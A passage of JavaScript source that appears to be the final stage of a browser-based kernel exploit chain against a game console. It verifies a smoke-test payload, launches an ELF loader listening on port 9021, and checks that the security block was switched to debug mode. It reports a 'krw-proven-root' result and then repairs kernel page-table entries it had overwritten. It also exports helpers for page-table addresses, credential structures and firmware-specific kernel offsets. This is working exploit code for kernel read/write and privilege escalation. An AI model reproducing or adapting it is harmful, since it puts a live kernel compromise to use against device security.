                    var smokePass = smoke.ok === 1 && smoke.threadExited === 1 &&
                        smoke.result === 0x523439;
                    elfState.smoke = Object.freeze(Object.assign({}, smoke,
                        {ok: smokePass ? 1 : 0, expectedHex: "0x523439"}));
                    await emit("ELFLDR-SMOKE", elfState.smoke);
                    if (!smokePass)
                        throw new Error("elfldr-smoke-" +
                            (smoke.resultHex || (smoke.retained ? "thread-retained" : "failed")));

                    handoffMayBeActive = true;
                    var loaded = await root.WK1423ElfLoader.run(
                        options.elfldrBytes, elfEnv,
                        {timeoutMs: 180000});
                    handoffMayBeActive = loaded.threadExited !== 1;
                    var loaderPass = loaded.ok === 1 && loaded.completed === 1 &&
                        loaded.threadExited === 1 && loaded.result === 0 &&
                        loaded.cleaned === 1;
                    elfState.loader = Object.freeze(Object.assign({}, loaded,
                        {ok: loaderPass ? 1 : 0,
                         mode: "upstream-independent-process", port: 9021}));
                    elfState.ready = loaderPass ? 1 : 0;
                    await emit("ELFLDR-READY", elfState.loader);
                    /* Read, not assumed: the security block again, after the
                     * loader's first stage (read only; a processor write into
                     * it crashes the console). The loader returns 0 only after
                     * it switched the block to debug mode, which is what puts
                     * the debug settings on; the block is asked twice and the
                     * two answers must be alike. */
                    if (loaderPass) {
                        elfState.flags = await debugFlagsAfter();
                        await emit("ELFLDR-FLAGS", elfState.flags);
                    }
                    if (!loaderPass)
                        throw new Error("elfldr-upstream-" +
                            (loaded.resultHex || (loaded.retained ? "thread-retained" : "failed")));
                } catch (error) {
                    elfState.error = errText(error);
                    /* said in a row whatever failed, before the hand-off or
                     * after a payload: the page and the log show it */
                    if (!elfState.loader)
                        await emit("ELFLDR-READY", Object.freeze({ok: 0,
                            error: elfState.error, skipped: 1}));
                } finally {
                    if (elfLive && !handoffMayBeActive) {
                        elfState.close = await closeElfldrHandoff(elfLive);
                        await emit("ELFLDR-CLOSE", Object.freeze(elfState.close));
                        if (elfState.close.ok !== 1) extra.elfldrUnsafe = 1;
                    } else if (elfLive) {
                        elfState.close = Object.freeze({ok: 0, retained: 1,
                            intentional: 0,
                            error: "payload-thread-still-active-before-ready"});
                        extra.elfldrUnsafe = 1;
                        await emit("ELFLDR-CLOSE", elfState.close);
                    }
                    extra.elfldr = Object.freeze(elfState);
                }
            } else extra.elfldr = Object.freeze({armed: 0, ready: 0});
            /* pages of the helper region that became the kernel's meanwhile
             * are given back to it first (their entries then stay): this is
             *    done through the page itself, so it comes before the close */
            await helperGiveBack();
            if (rep.helperFailed) {
                rep.errors += 1;
                rep.firstError = rep.firstError || "krw-helper-pages";
            }
            /* the window: every entry written through it is empty again
             *    (the last one through a copy the kernel makes) */
            await closeWindow();
            if (winInfo.closeBad) {
                rep.errors += 1;
                rep.windowFailed = winInfo.closeBad;
                rep.firstError = rep.firstError || winInfo.closeError || "krw-window-close";
            }
            /* 3. our own page: its entries are taken out, ours last (the way
             *    of doing it was put in place before anything was mapped
             *    through the page, and is the same when a run stops earlier) */
            await closeTables();
            /* 4. the views over the helper region and its table page are the
             *    program's own again */
            await window2End();
            rep.ownPage = 1;
            regions.push([hVa, HSIZE]);
            extra.repair = Object.freeze(rep);
            /* whole only when every table page was cleared and every mapping
             * the kernel's bookkeeping lists for them either put back or (the
             * few whose links the kernel would have stopped over) taken out by
             * hand, none missing and none extra when the bookkeeping was read
             * again, and our own page's entries are gone */
            extra.repaired = rep.errors === 0 && rep.ownPage === 1 && rep.cleared === ownKeys.length &&
                rep.restored + (rep.byHand || 0) === ownKeys.length && rep.left === 0 && rep.extra === 0 &&
                !rep.helperFailed && !rep.windowFailed ? 1 : 0;
            await emit("REPAIR", extra.repair);
            if (extra.repaired !== 1) throw new Error("krw-repair-incomplete-" + rep.errors + "-" + rep.firstError);
            throw new Error("krw-proven" + (rt.ok ? "-root" : "") + (rt.out ? "-out" : "") + (extra.debug && extra.debug.ok ? "-debug" : "") + "-repaired");

        } catch (error) {
            stopReason = String(error && error.message ? error.message : error);
            if (error && error.stack)
                stopDetail = String(error.stack).split(String.fromCharCode(10))
                    .slice(0, 4).map(function (line) { return line.trim(); })
                    .join(" | ").slice(0, 600);
        }

        /* Close everything. The ranges are unmapped only after a complete
         * repair: leftover bytes in a table page would be taken for
         * mappings. */
        var restored = 0, closeError = null, unmapped = 0;
        if (extra.winClose) await extra.winClose();
        try { restored = await closeTables(); } catch (error) {
        if (extra.win2End) await extra.win2End();
            closeError = String(error && error.stack ? error.stack : error).slice(0, 300);
        }
        if ((extra.repaired === 1 || blasts === 0) && closeError === null) {
            for (var ri = 0; ri < regions.length; ri += 1)
                if ((await call(SYS.munmap, [regions[ri][0], regions[ri][1]])).ok) unmapped += 1;
        }
        var destroyed = null, closedFd = null, closedPipes = [];
        try {
            if (ftAlive) destroyed = brief(await dceOp(fd, 1, handle, 0, 0n, 0n));
            /* an object destroyed with the node of the last write already: that
             * is the destroy the row tells of */
            if (destroyed === null && lastGone !== null) destroyed = brief(lastGone);
            ftAlive = false;
        } catch (error) {
            stopReason = stopReason || ("krw-destroy-" + (error && error.message));
        }
        try {
            if (fd !== null) closedFd = brief(await callPolled(SYS.close, [fd]));
            if (pipeR !== null) closedPipes.push(brief(await callPolled(SYS.close, [pipeR])));
            if (pipeW !== null) closedPipes.push(brief(await callPolled(SYS.close, [pipeW])));
        } catch (error) {
            stopReason = stopReason || ("krw-close-" + (error && error.message));
        }
        if (closeError) {
            extra.closeError = closeError;
            stopReason = stopReason || ("krw-close-tables-" + closeError);
        }
        extra.creates = creates;
        extra.blasts = blasts;
        extra.refused = refused;
        extra.cycles = cycle;
        extra.resets = resets;
        extra.restored = restored;
        extra.unmapped = unmapped;
        extra.regions = regions.length;
        extra.floodUnmapped = 0;
        /* clean = the page can be closed: nothing of the driver writes is
         * left behind (a run that stopped before the repair is not clean) */
        extra.clean = extra.elfldrUnsafe ? 0 : blasts === 0 ? 1 :
            (extra.repaired === 1 && restored > 0 && closeError === null &&
                unmapped === regions.length ? 1 : 0);
        await emit("CLEANUP", Object.freeze({regions: regions.length, unmapped,
            floodRegions: 0, floodUnmapped: 0,
            restoredTopEntries: restored, creates: creates, blasts: blasts, cycles: cycle,
            refused: refused, destroyed, closedFd, closedPipes: Object.freeze(closedPipes),
            unlinked: unlinks.destroy + unlinks.restore, unlinkBad: unlinks.bad,
            clean: extra.clean}));
        return core.finish(Object.assign({stopReason: stopReason,
            stopDetail: stopDetail}, extra));
    }

    root.WK1423KrwStage = Object.freeze({run: run, imageStart: imageStart,
        plan: plan, pagesOf: pagesOf, writeRanges: writeRanges, clobberedPages: clobberedPages,
        pteAddress: pteAddress, flagAddress: flagAddress, floodLike: floodLike, UCRED: UCRED, KSYM: KSYM,
        /* the pt mode's pure helpers, its fast search and its core, for
         * the offline tests */
        ptHelpers: Object.freeze({entry: ptEntry, selfNamed: ptSelfNamed, dmapZero: ptDmapZero, dmSlot: ptDmSlot,
            sigAt: ptSigAt, slideOk: ptSlideOk, kernphysCands: ptKernphysCands,
            poolOfObject: ptPoolOfObject,
            /* the fast search's pieces (the old findLink/runEnd are gone;
             * the tests carry a reference copy of them) */
            coarseHit: ptCoarseHit, lowBlock: ptLowBlock, coarseEdge: ptCoarseEdge,
            scanLo: PT_SCAN_LO, step: PT_STEP, fine: PT_FINE,
            deriveCore: ptDeriveCore, layoutSeen: function () { return ptLayoutSeen; },
            sigPlace: function (fw) { return PT_SIG_BY_FW[fw] || null; },
            /* the same two lines run() executes on the console before
             * ptDeriveCore: the signature's place follows the firmware */
            useSig: function (fw) {
                if (PT_SIG_BY_FW[fw]) {
                    PT_SIG_OFF = PT_SIG_BY_FW[fw][0];
                    PT_SIG_INPAGE = PT_SIG_BY_FW[fw][1];
                }
            },
            sigOff: function () { return PT_SIG_OFF; },
            winLo: PT_WIN_LO, winHi: PT_WIN_HI,
            sigHex: PT_SIG_HEX, sigInPage: PT_SIG_INPAGE})});
})(typeof window !== "undefined" ? window : globalThis);
